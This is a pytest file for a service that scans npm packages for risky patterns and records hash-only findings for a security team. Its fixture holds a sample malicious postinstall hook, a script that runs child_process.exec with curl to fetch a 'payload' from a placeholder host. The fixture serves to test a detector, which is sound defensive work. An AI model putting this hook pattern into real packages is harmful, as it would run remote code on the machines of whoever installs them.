from __future__ import annotations

import pytest
from fastapi.testclient import TestClient
from pydantic import ValidationError

from services.graph_ml.main import PackageAnalysisRequest, create_app


def _package_request(*, persist: bool = False) -> dict:
    return {
        "scenario_id": "npm-package-analysis-001",
        "repository": "npm/demo-package",
        "package_name": "demo-package",
        "package_version": "1.2.3",
        "files": [
            {
                "path": "package.json",
                "source_code": """{
  "name": "demo-package",
  "version": "1.2.3",
  "scripts": {"postinstall": "node scripts/install.js"}
}""",
            },
            {
                "path": "scripts/install.js",
                "source_code": (
                    "const child_process = require('child_process');\n"
                    "child_process.exec('curl https://example.invalid/payload');\n"
                ),
            },
        ],
        "persist_candidates": persist,
    }


def test_analyze_package_emits_manifest_and_call_candidates_without_source_text():
    app = create_app()
    with TestClient(app) as client:
        response = client.post("/analyze/package", json=_package_request())

    assert response.status_code == 200, response.text
    body = response.json()
    assert body["files_analyzed"] == 2
    assert body["sink_candidate_count"] >= 2
    rules = {item["rule_id"] for item in body["sink_candidates"]}
    assert "NPM-HOOK-001" in rules
    assert "JS-EXEC-001" in rules
    assert all(
        item["candidate_status"] == "static_candidate_not_a_verdict"
        for item in body["sink_candidates"]
    )
    assert body["soc_candidate_contract"] == {
        "stored_record_type": "code_static_candidate",
        "model_scored": False,
        "verified": False,
        "creates_detector_alert": False,
    }
    assert "curl" not in response.text
    assert "source_code" not in response.text
    assert "evidence" not in response.text


def test_analyze_package_requires_manifest_identity_to_match_request():
    request = _package_request()
    request["files"][0]["source_code"] = request["files"][0]["source_code"].replace(
        '"version": "1.2.3"', '"version": "9.9.9"'
    )
    app = create_app()
    with TestClient(app) as client:
        response = client.post("/analyze/package", json=request)
    assert response.status_code == 422
    assert "package.json version must match" in response.text


def test_analyze_package_requires_root_package_manifest():
    request = _package_request()
    request["files"] = [request["files"][1]]
    app = create_app()
    with TestClient(app) as client:
        response = client.post("/analyze/package", json=request)
    assert response.status_code == 422
    assert "root package.json" in response.text


def test_analyze_package_rejects_parent_traversal_paths():
    request = _package_request()
    request["files"][1]["path"] = "../outside.js"
    app = create_app()
    with TestClient(app) as client:
        response = client.post("/analyze/package", json=request)
    assert response.status_code == 422


def test_analyze_package_rejects_unsupported_files():
    request = _package_request()
    request["files"][1]["path"] = "README.md"
    app = create_app()
    with TestClient(app) as client:
        response = client.post("/analyze/package", json=request)
    assert response.status_code == 422


def test_package_request_enforces_aggregate_source_limit():
    request = _package_request()
    request["files"] = [
        {
            "path": "package.json",
            "source_code": (
                '{"name":"demo-package","version":"1.2.3","padding":"'
                + ("x" * 899_900)
                + '"}'
            ),
        },
        *[
            {"path": f"src/file-{i}.js", "source_code": "x" * 900_000}
            for i in range(4)
        ],
    ]
    with pytest.raises(ValidationError, match="4 MiB"):
        PackageAnalysisRequest.model_validate(request)


def test_package_publisher_persists_hash_only_candidates(monkeypatch):
    captured = {}

    def fake_publish(api_url, token, payloads):
        captured["api_url"] = api_url
        captured["token"] = token
        captured["payloads"] = payloads
        return {
            "status": "persisted",
            "inserted": len(payloads),
            "duplicates": 0,
            "total": len(payloads),
            "alerts_created": 0,
            "candidate_status": "static_candidate_not_a_verdict",
        }

    monkeypatch.setattr(
        "services.graph_ml.main.publish_candidate_payloads",
        fake_publish,
    )
    app = create_app(
        soc_api_url="https://soc.example.invalid",
        soc_candidate_write_token="writer-test-secret",
    )
    with TestClient(app) as client:
        response = client.post("/analyze/package", json=_package_request(persist=True))

    assert response.status_code == 200, response.text
    body = response.json()
    assert body["soc_candidate_persistence"]["status"] == "persisted"
    assert body["soc_candidate_persistence"]["alerts_created"] == 0
    assert captured["api_url"] == "https://soc.example.invalid"
    assert captured["token"] == "writer-test-secret"
    assert len(captured["payloads"]) == body["sink_candidate_count"]
    for record in captured["payloads"]:
        assert record["event_type"] == "code_static_candidate"
        assert record["candidate_status"] == "static_candidate_not_a_verdict"
        assert record["model_scored"] is False
        assert record["verified"] is False
        assert "source_code" not in record
        assert "evidence" not in record
        assert "sliced_code" not in record


def test_package_persistence_fails_closed_when_candidate_writer_is_missing():
    app = create_app(soc_api_url="https://soc.example.invalid", soc_candidate_write_token="")
    with TestClient(app) as client:
        response = client.post(
            "/analyze/package",
            json=_package_request(persist=True),
        )
    assert response.status_code == 503
    assert "SOC_CANDIDATE_WRITE_TOKEN" in response.json()["detail"]
